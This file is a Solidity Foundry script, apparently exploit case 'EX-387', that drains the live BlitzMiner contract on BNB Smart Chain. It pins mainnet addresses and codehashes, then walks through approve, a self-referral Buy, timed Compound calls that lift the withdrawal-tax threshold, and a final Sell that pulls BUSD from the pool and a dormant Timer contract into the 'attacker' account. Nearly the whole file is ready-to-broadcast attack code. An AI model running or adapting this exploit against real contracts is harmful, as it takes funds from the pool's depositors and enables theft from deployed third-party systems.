// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

// EX-387 Blitz Labs BlitzMiner self-referral + trainer/Timer payout drain (BSC chain id 56).
// Default DRY_RUN=true => read-only preflight only, no key, no transaction.
// Broadcast requires run.sh --broadcast + CONFIRM_BROADCAST=YES + PRIVATE_KEY env.
// No keys or key-bearing URLs in files.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
}
interface IERC20 {
    function balanceOf(address who) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}
interface IMiner {
    function owner() external view returns (address);
    function enabled() external view returns (bool);
    function contractStarted() external view returns (bool);
    function getBalance() external view returns (uint256);
    function COMPOUND_FOR_NO_TAX_WITHDRAWAL() external view returns (uint256);
    function WITHDRAWAL_TAX() external view returns (uint256);
    function REFERRAL() external view returns (uint256);
    function Buy(address ref, uint256 amount) external;
    function Compound(bool isCompound) external;
    function Sell() external;
    function getUserInfo(address adr) external view returns (
        uint256 initialDeposit, uint256 userDeposit, uint256 miners, uint256 claimedQubic,
        uint256 lastCompound, address referrer, uint256 referrals, uint256 totalWithdrawn,
        uint256 referralQubicRewards, uint256 dailyCompoundBonus, uint256 lastWithdrawTime
    );
    function getQubicSinceLastCompound(address adr) external view returns (uint256);
    function getMyQubic() external view returns (uint256);
    function calculateQubicSell(uint256 qubic) external view returns (uint256);
}
interface ITimer { function BUSD_balance_check() external view returns (uint256); }

contract EX387BlitzMiner {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MINER = 0xa03a23450662Bdb4A37fCe0d5910a17EB9512e12;
    address constant TIMER = 0x27b68Da124A01b1d633e7F5DA196e12Fc0644BCa;
    address constant BUSD  = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant OWNER = 0x3E3f226455119d58574D7C4b9F0Fdaa25209dd46;
    bytes32 constant H_MINER = 0x2e385321ea020a2ab3883e2eaf8caed27b55118b68c6317d7be90b73e73df690;
    bytes32 constant H_TIMER = 0x6920d40d417bc55824ade390964cf6bc181b8677de6a75881a1653c1ac1bbec3;
    bytes32 constant H_BUSD  = 0xd2417b9d5d4dab7c4b4aeeb9913a3e3e8d25c1a426849a8abdb5575d96e5dfcd;
    uint256 constant BUDGET_CAP = 5e18; // exact min deposit
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    function run() external {
        require(block.chainid == 56, "wrong chain: expected BSC 56");
        require(MINER.codehash == H_MINER, "BlitzMiner codehash changed");
        require(TIMER.codehash == H_TIMER, "Timer codehash changed");
        require(BUSD.codehash == H_BUSD, "BUSD codehash changed");
        require(IMiner(MINER).owner() == OWNER, "owner changed");
        require(IMiner(MINER).enabled(), "miner disabled");
        require(IMiner(MINER).contractStarted(), "not started");
        require(IMiner(MINER).COMPOUND_FOR_NO_TAX_WITHDRAWAL() == 2, "live threshold != 2; strategy changed");
        require(IMiner(MINER).WITHDRAWAL_TAX() == 600, "withdrawal tax != 600");
        uint256 poolBal = IERC20(BUSD).balanceOf(MINER);
        uint256 timerBal = IERC20(BUSD).balanceOf(TIMER);
        emit log_named_uint("block", block.number);
        emit log_named_uint("miner_busd_balance", poolBal);
        emit log_named_uint("timer_busd_balance", timerBal);
        emit log_named_uint("COMPOUND_FOR_NO_TAX_WITHDRAWAL", IMiner(MINER).COMPOUND_FOR_NO_TAX_WITHDRAWAL());
        // State relies on dormant Timer 17.334 BUSD being swept on first Buy; abort if already swept
        bool dryRun = vm.envOr("DRY_RUN", true);
        string memory op = vm.envOr("OP", string("status"));
        emit log_named_string("op", op);
        emit log_named_uint("dry_run", dryRun ? 1 : 0);
        if (!dryRun) {
            require(timerBal > 17e18 && poolBal > 28e18, "initial pool/timer state changed; recompute economics");
        }
        if (dryRun || _eq(op, "status")) {
            emit log_named_uint("READ_ONLY_STATUS_NO_TX", 1);
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        emit log_named_address("attacker", attacker);
        if (_eq(op, "approve")) {
            emit log_named_uint("allowance_before", IERC20(BUSD).allowance(attacker, MINER));
            vm.startBroadcast(pk);
            IERC20(BUSD).approve(MINER, BUDGET_CAP);
            vm.stopBroadcast();
            emit log_named_uint("allowance_after", IERC20(BUSD).allowance(attacker, MINER));
        } else if (_eq(op, "buy")) {
            require(IERC20(BUSD).balanceOf(attacker) >= BUDGET_CAP, "BUSD balance < 5");
            require(IERC20(BUSD).allowance(attacker, MINER) >= BUDGET_CAP, "allowance < 5; run OP=approve first");
            vm.startBroadcast(pk);
            IMiner(MINER).Buy(attacker, BUDGET_CAP); // self-referral
            vm.stopBroadcast();
            (,,,,, , , , , uint256 bonus,) = IMiner(MINER).getUserInfo(attacker);
            emit log_named_uint("post_buy_dailyCompoundBonus", bonus);
            emit log_named_uint("post_buy_miner_busd", IERC20(BUSD).balanceOf(MINER));
            emit log_named_uint("post_buy_timer_busd", IERC20(BUSD).balanceOf(TIMER));
        } else if (_eq(op, "compound")) {
            (,,,, uint256 lastCompound, , , , , uint256 bonusBefore,) = IMiner(MINER).getUserInfo(attacker);
            require(block.timestamp >= lastCompound + 12 hours, "must wait >=12h between compounds");
            vm.startBroadcast(pk);
            IMiner(MINER).Compound(true);
            vm.stopBroadcast();
            ( , , uint256 minersAfter, , , , , , , uint256 bonusAfter,) = IMiner(MINER).getUserInfo(attacker);
            emit log_named_uint("post_compound_bonus", bonusAfter);
            emit log_named_uint("post_compound_miners", minersAfter);
        } else if (_eq(op, "sell")) {
            ( , , , , uint256 lastCompound, , , , , uint256 bonus,) = IMiner(MINER).getUserInfo(attacker);
            require(bonus >= 2, "dailyCompoundBonus < 2 -> Sell would be 60% taxed; compound until >=2");
            require(block.timestamp >= lastCompound + 24 hours, "must wait >=24h since last compound for full-day accrual");
            vm.startBroadcast(pk);
            IMiner(MINER).Sell();
            vm.stopBroadcast();
            emit log_named_uint("post_sell_attacker_busd", IERC20(BUSD).balanceOf(attacker));
            emit log_named_uint("post_sell_miner_busd", IERC20(BUSD).balanceOf(MINER));
            emit log_named_uint("post_sell_attacker_miners", _miners(attacker));
        } else {
            revert("OP must be status|approve|buy|compound|sell");
        }
    }
    function _miners(address a) internal view returns (uint256 m) {
        (,,m,,,,,,,,) = IMiner(MINER).getUserInfo(a);
    }
    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
